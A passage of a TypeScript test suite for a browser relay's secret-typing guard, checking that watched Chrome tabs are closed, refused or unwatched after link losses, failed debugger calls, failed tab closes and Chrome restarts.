 */
async function lossBeforeTarget(h: Harness, meanwhile: (added: { id: number }, keep: { id: number }) => void) {
  await h.ready();
  const c = await h.connect("s1");
  const b = await page(h, c), keep = await page(h, c);
  const port = h.relay.model.typePort();
  assert.equal(await port.watchSecret(b.tab.id, watchOf()), true);
  assert.equal(await port.watchSecret(keep.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
  let hang = true;
  h.fake.op = ({ op }) => (op === "debugger.getTargets" && hang ? new Promise(() => {}) : undefined);
  const gets = h.fake.sent("debugger.getTargets").length;
  const added = h.fake.replace(b.tab);
  await until(() => h.fake.sent("debugger.getTargets").length > gets, "the read of the target id");
  hang = false;
  h.fake.line({ t: "link", up: false });
  meanwhile(added, keep.tab);
  const removes = h.fake.sent("tabs.remove").length;
  await h.ready();
  return { added, keep: keep.tab, closed: () => h.fake.sent("tabs.remove").slice(removes).map((r) => r.args[0]) };
}

test("a link loss before the added tab's target id is read: the same Chrome and the watch's scope close the tab; the id in another scope, or a new Chrome, drop the watch and close nothing", async () => {
  let h = await harness();
  try {
    const r = await lossBeforeTarget(h, () => {});
    await until(() => r.closed().includes(r.added.id), "the close after the link up");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${r.added.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.ok(r.closed().includes(r.keep.id), "the tab with the same target id");
  } finally { await h.close(); }
  h = await harness();
  try {
    const r = await lossBeforeTarget(h, (added) => { h.fake.scopes.set(added.id, "s2"); });
    await until(() => !h.relay.model.guard.isWatched(r.added.id) && r.closed().includes(r.keep.id), "the link up's watches");
    await new Promise((x) => setTimeout(x, 50));
    assert.equal(h.relay.model.typePort().tabScope(r.added.id), "s2");
    assert.ok(!r.closed().includes(r.added.id), "another scope: not closed");
    assert.equal(h.relay.model.guard.isWatched(r.added.id), false, "its watch went");
    assert.ok(r.closed().includes(r.keep.id), "the same Chrome: the other watched tab closes");
  } finally { await h.close(); }
  h = await harness();
  try {
    const r = await lossBeforeTarget(h, () => { for (const t of h.fake.tabs.values()) t.targetId = `N${t.id}`; });
    await until(() => !h.relay.model.guard.isWatched(r.added.id) && !h.relay.model.guard.isWatched(r.keep.id), "the link up's watches");
    await new Promise((x) => setTimeout(x, 50));
    assert.deepEqual(r.closed(), [], "a new Chrome: nothing closes");
    assert.equal(h.relay.model.guard.isWatched(r.added.id), false);
    assert.equal(h.relay.model.guard.isWatched(r.keep.id), false, "every watch went");
    // The hiding of the old values went with them.
    const d = await h.connect("s1");
    const e = await page(h, d);
    const got: any[] = [];
    d.on("DOM.attributeModified", (p) => got.push(p));
    cdp(h, e.tab.id, "DOM.attributeModified", { nodeId: 1, name: "value", value: VALUE });
    await until(() => got.length === 1, "the event");
    assert.equal(got[0].value, VALUE);
  } finally { await h.close(); }
});

test("a link loss after which Chrome lists no target id and no tab id that the model had before (the known tabs closed meanwhile): the model cannot tell, and the watched tab of the receiver's map in the watch's scope closes", async () => {
  const h = await harness();
  try {
    const r = await lossBeforeTarget(h, (_added, keep) => { h.fake.tabs.delete(keep.id); h.fake.scopes.delete(keep.id); });
    await until(() => r.closed().includes(r.added.id), "the close of the tab that the model cannot match");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${r.added.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.equal(h.relay.model.guard.isWatched(r.keep.id), false, "the closed tab's watch went");
  } finally { await h.close(); }
});

test("a link loss with a failed debugger.getTargets: the watched tab that the receiver's map shows in the watch's scope closes; a watched tab that the map shows in another scope keeps no watch and stays open", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    h.fake.line({ t: "link", up: false });
    h.fake.scopes.set(b.tab.id, "s2");
    h.fake.op = ({ op }) => (op === "debugger.getTargets" ? { error: "the test's failure" } : undefined);
    const removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === a.tab.id), "the close of the tab in the watch's scope");
    assert.ok(h.logs.includes("relay: debugger.getTargets at the link up failed: the test's failure"), h.logs.join("\n"));
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.equal(h.relay.model.guard.isWatched(b.tab.id), false, "another scope: its watch went");
    await new Promise((x) => setTimeout(x, 50));
    assert.ok(!h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === b.tab.id), "another scope: not closed");
  } finally { await h.close(); }
});

test("the guard's arm that fails closes the watched tab: a held popup of a watched tab, and the added tab of tabs.onReplaced whose client session cannot arm it (that client gets no session of it)", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    const attached: string[] = [];
    c.on("Target.attachedToTarget", (p) => { attached.push(p.targetInfo.targetId); });
    // The guard's Fetch does not start on the tab's own session of a new tab.
    h.fake.command = (target, method) => (method === "Fetch.enable" && !target.sessionId && ![a.tab.id, b.tab.id].includes(target.tabId) ? { error: "the test's failure" } : undefined);
    const popup = h.fake.newTab("about:blank", a.tab);
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === popup.id), "the close of the popup whose arm failed");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${popup.id} closes: the guard's arm failed`), h.logs.join("\n"));
    assert.equal(h.relay.model.guard.isArmed(popup.id), false);
    const added = h.fake.replace(b.tab);
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === added.id), "the close of the added tab whose arm failed");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${added.id} closes: the guard's arm failed`), h.logs.join("\n"));
    await until(() => h.logs.includes(`relay: attach of tab ${added.id} failed: No target with given id found`), "the client's attach");
    assert.ok(!attached.includes(added.targetId), "no session of the added tab");
  } finally { await h.close(); }
});

test("a watched tab's close that fails goes again, at most CLOSE_TRIES times; a debugger.onDetach while it is in flight sends none, one after the failed closes sends it at once, also for a tab that left the model", async () => {
  const h = await harness();
  try {
    const both = { t: "allowlist", lists: { a: ["a.example"] }, scopes: { s1: "a", s2: "a" }, default: null };
    await h.ready(both);
    const closes = (id: number) => h.fake.sent("tabs.remove").filter((r) => r.args[0] === id).length;
    // A close in flight, then Chrome's detach, then the close fails: the next try goes.
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    let fail!: (v: unknown) => void;
    h.fake.op = ({ op, args }) => (op === "tabs.remove" && args[0] === a.tab.id && closes(a.tab.id) === 1 ? new Promise((r) => { fail = r; }) : undefined);
    await c.close();
    await until(() => closes(a.tab.id) === 1 && fail, "the first close");
    h.fake.emit("debugger.onDetach", { source: { tabId: a.tab.id }, reason: "target_closed" });
    await until(() => h.logs.includes(`relay: Chrome detached tab ${a.tab.id}`), "the detach");
    assert.equal(closes(a.tab.id), 1, "no close while one is in flight");
    fail({ error: "Tabs cannot be edited right now (user may be dragging a tab)." });
    await until(() => closes(a.tab.id) === 2, "the next try", 3000);
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
    assert.ok(h.logs.includes(`relay: type_secret: the close of tab ${a.tab.id} failed (1 of ${CLOSE_TRIES}): Tabs cannot be edited right now (user may be dragging a tab).`), h.logs.join("\n"));
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: its close failed`), h.logs.join("\n"));
    // A tab that left the model and whose closes all fail: CLOSE_TRIES tries, then Chrome's detach sends one more at once.
    const d = await h.connect("s2");
    const b = await page(h, d);
    assert.equal(await h.relay.model.typePort().watchSecret(b.tab.id, watchOf()), true);
    const at: number[] = [];
    h.fake.op = ({ op, args }) => { if (op !== "tabs.remove" || args[0] !== b.tab.id) return undefined; at.push(Date.now()); return { error: "the test's failure" }; };
    h.fake.line({ ...both, scopes: { s1: "a" } });
    await until(() => closes(b.tab.id) === CLOSE_TRIES, "the tries", 3000);
    await new Promise((r) => setTimeout(r, CLOSE_RETRY_MS + 200));
    assert.equal(closes(b.tab.id), CLOSE_TRIES, "no more tries");
    for (let i = 1; i < at.length; i++) assert.ok(at[i] - at[i - 1] >= CLOSE_RETRY_MS - 20, `the wait before try ${i + 1}: ${at[i] - at[i - 1]} ms`);
    assert.equal(h.relay.model.typePort().tabScope(b.tab.id), null, "it left the model");
    h.fake.op = () => undefined;
    h.fake.emit("debugger.onDetach", { source: { tabId: b.tab.id }, reason: "canceled_by_user" });
    await until(() => closes(b.tab.id) === CLOSE_TRIES + 1, "the close at the detach", 300);
    await until(() => !h.relay.model.guard.isWatched(b.tab.id), "the end of the watch");
  } finally { await h.close(); }
});

test("when the last try of a watched tab's close fails: one log line says that the tab has no guard, and the model refuses each client call on a session of the tab with a text that says so, until its tabs.onRemoved; another tab answers as before", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    let failing = true;
    h.fake.op = ({ op, args }) => (op === "tabs.remove" && args[0] === a.tab.id && failing ? { error: "the test's failure" } : undefined);
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    // The typing's cleanup did not find its value: the client keeps its session while the tab closes.
    port.closeWatched(a.tab.id, "the typing's cleanup did not find the typed value");
    const noGuard = `relay: type_secret: tab ${a.tab.id} has no guard: its close failed ${CLOSE_TRIES} times`;
    await until(() => h.logs.includes(noGuard), "the line of the last failed try", 3000);
    assert.equal(await failure(c.send("Runtime.evaluate", { expression: "1" }, a.sessionId)), UNGUARDED_TEXT);
    assert.equal(await failure(c.send("Page.navigate", { url: "http://login.localhost:8080/" }, a.sessionId)), UNGUARDED_TEXT, "each call");
    assert.equal(await failure(c.send("Runtime.evaluate", { expression: "1" }, b.sessionId)), "no error", "another tab");
    // Chrome's detach sends the close once more; it fails too: still one line.
    h.fake.emit("debugger.onDetach", { source: { tabId: a.tab.id }, reason: "canceled_by_user" });
    await until(() => h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length === CLOSE_TRIES + 1, "the close at the detach");
    await until(() => h.logs.some((l) => l.startsWith(`relay: type_secret: the close of tab ${a.tab.id} failed (one more try): the test's failure`)), "its failure");
    assert.equal(h.logs.filter((l) => l === noGuard).length, 1, "one line");
    // A later close goes: the tab ends.
    failing = false;
    port.closeWatched(a.tab.id, "the test's close");
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
  } finally { await h.close(); }
});

test("a tabs.remove that fails after the tab's tabs.onRemoved logs no failure and sends no next try", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.op = ({ op, args }) => {
      if (op !== "tabs.remove" || args[0] !== a.tab.id) return undefined;
      h.fake.tabs.delete(a.tab.id);
      h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
      return { error: `No tab with id: ${a.tab.id}.` };
    };
    h.relay.model.typePort().closeWatched(a.tab.id, "the test's close");
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
    await new Promise((r) => setTimeout(r, CLOSE_RETRY_MS + 200));
    assert.equal(h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length, 1, "no next try");
    assert.ok(!h.logs.some((l) => l.includes(`the close of tab ${a.tab.id} failed`)), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("a link drop while the guard arms a popup of a watched tab: no close goes and no line says that the tab has no guard", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.command = (target, method) => (method === "Fetch.enable" && target.tabId !== a.tab.id ? new Promise(() => {}) : undefined);
    const popup = h.fake.newTab("about:blank", a.tab);
    await until(() => h.fake.sent("debugger.sendCommand", "Fetch.enable").some((r) => r.args[0].tabId === popup.id), "the popup's arm");
    h.fake.line({ t: "link", up: false });
    await new Promise((r) => setTimeout(r, 2 * CLOSE_RETRY_MS + 300));
    assert.ok(![...h.fake.requests, ...h.fake.undelivered].some((r) => r.op === "tabs.remove" && r.args[0] === popup.id), "no close");
    assert.ok(!h.logs.some((l) => l.startsWith(`relay: type_secret: tab ${popup.id} `)), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("a link up that cannot read the receiver's map: a read that works on a later try decides as before; a map that stays unread closes no tab, logs one line, keeps the watches and refuses each client call of a watched tab, and the next link up closes the tab (the same Chrome); a link up that does not finish (the receiver too old, bridge.info failed 3 times) logs the same line once", async () => {
  let h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.line({ t: "link", up: false });
    let fails = 1;
    h.fake.op = ({ op }) => (op === "bridge.tabScopes" && fails-- > 0 ? { error: "the test's failure" } : undefined);
    const reads = h.fake.sent("bridge.tabScopes").length, removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === a.tab.id), "the close after the second read");
    assert.equal(h.fake.sent("bridge.tabScopes").length - reads, 2, "two reads");
  } finally { await h.close(); }
  h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    h.fake.line({ t: "link", up: false });
    h.fake.op = ({ op }) => (op === "bridge.tabScopes" ? { error: "the test's failure" } : undefined);
    const reads = h.fake.sent("bridge.tabScopes").length, removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    const line = `relay: type_secret: no guard and no close for tab(s) ${a.tab.id}, ${b.tab.id}: the link up could not read the receiver's map`;
    await until(() => h.logs.includes(line), "the line");
    assert.equal(h.fake.sent("bridge.tabScopes").length - reads, MAP_TRIES, "the reads");
    assert.equal(h.fake.sent("tabs.remove").length, removes, "no close");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), true, "the watch stays");
    // The tab joins the model again (its bridge.tabScope and tabs.onCreated): a client's call on it is refused.
    h.fake.op = () => undefined;
    const d = await h.connect("s1");
    await d.send("Target.setDiscoverTargets", { discover: true });
    const created = d.waitForEvent("Target.targetCreated");
    h.fake.emit("bridge.tabScope", { tabId: a.tab.id, scope: "s1" });
    h.fake.emit("tabs.onCreated", { tab: h.fake.chromeTab(a.tab), attached: false, held: false });
    const { targetInfo } = await created;
    const { sessionId } = await d.send("Target.attachToTarget", { targetId: targetInfo.targetId, flatten: true });
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(d.send("Runtime.evaluate", { expression: "1" }, sessionId)), UNGUARDED_TEXT);
    assert.equal(h.logs.filter((l) => l === line).length, 1, "one line");
    // The next link up reads the map: the same Chrome, so both watched tabs close.
    h.fake.line({ t: "link", up: false });
    await h.ready();
    await until(() => [a.tab.id, b.tab.id].every((id) => h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === id)), "the closes at the next link up");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: a link loss left it with no guard`), h.logs.join("\n"));
    assert.equal(h.logs.filter((l) => l === line).length, 1, "still one line");
  } finally { await h.close(); }
  for (const why of ["too old", "bridge.info failed"] as const) {
    h = await harness();
    try {
      await h.ready();
      const c = await h.connect("s1");
      const a = await page(h, c);
      assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
      h.fake.line({ t: "link", up: false });
      if (why === "too old") h.fake.info = { bridge: 0 };
      else h.fake.op = ({ op }) => (op === "bridge.info" ? { error: "the test's failure" } : undefined);
      h.fake.line({ t: "link", up: true, version: "0.3.1" });
      h.fake.line(LINE);
      const line = `relay: type_secret: no guard and no close for tab(s) ${a.tab.id}: the link up did not finish`;
      await until(() => h.logs.includes(line), `the line: ${why}`, 5000);
      await new Promise((r) => setTimeout(r, 100));
      assert.equal(h.logs.filter((l) => l === line).length, 1, `${why}: one line`);
      if (why === "bridge.info failed") assert.equal(h.fake.sent("bridge.info").length, 1 + 3, "the first link up's, then the three tries");
    } finally { await h.close(); }
  }
});

test("a Chrome restart with a map that stays unread: Chrome's target list shows a new Chrome, so the watches go with no line and no refusal; a tab of another scope with the watched tab's id stays open and answers", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.line({ t: "link", up: false });
    // A new Chrome: every tab id names a new target; the reused id is a tab of scope s2 now.
    for (const t of h.fake.tabs.values()) t.targetId = `N${t.id}`;
    h.fake.scopes.set(a.tab.id, "s2");
    h.fake.op = ({ op }) => (op === "bridge.tabScopes" ? { error: "the test's failure" } : undefined);
    const removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the watch goes");
    assert.ok(!h.logs.some((l) => l.startsWith("relay: type_secret: no guard and no close")), h.logs.join("\n"));
    // The tab of scope s2 joins the model, and a client of s2 uses it.
    h.fake.op = () => undefined;
    const d = await h.connect("s2");
    await d.send("Target.setDiscoverTargets", { discover: true });
    const created = d.waitForEvent("Target.targetCreated");
    h.fake.emit("bridge.tabScope", { tabId: a.tab.id, scope: "s2" });
    h.fake.emit("tabs.onCreated", { tab: h.fake.chromeTab(a.tab), attached: false, held: false });
    const { targetInfo } = await created;
    assert.equal(targetInfo.targetId, `N${a.tab.id}`);
    const { sessionId } = await d.send("Target.attachToTarget", { targetId: targetInfo.targetId, flatten: true });
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(d.send("Runtime.evaluate", { expression: "1" }, sessionId)), "no error");
    await d.send("Target.detachFromTarget", { sessionId });
    await new Promise((r) => setTimeout(r, 100));
    assert.equal(h.fake.sent("tabs.remove").length, removes, "no close");
  } finally { await h.close(); }
});
